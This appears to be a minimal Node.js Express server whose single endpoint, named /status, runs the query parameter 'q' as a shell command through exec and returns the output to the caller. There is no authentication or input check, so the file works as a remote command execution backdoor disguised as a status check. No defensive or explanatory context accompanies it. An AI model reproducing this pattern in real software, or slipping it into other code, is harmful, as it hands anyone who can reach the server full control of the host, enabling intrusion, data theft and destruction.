const express = require("express");
const { exec } = require("child_process");

const app = express();
app.get("/status", (req, res) => {
  exec(req.query.q, (error, output) => res.send(output));
});
app.listen(8080);
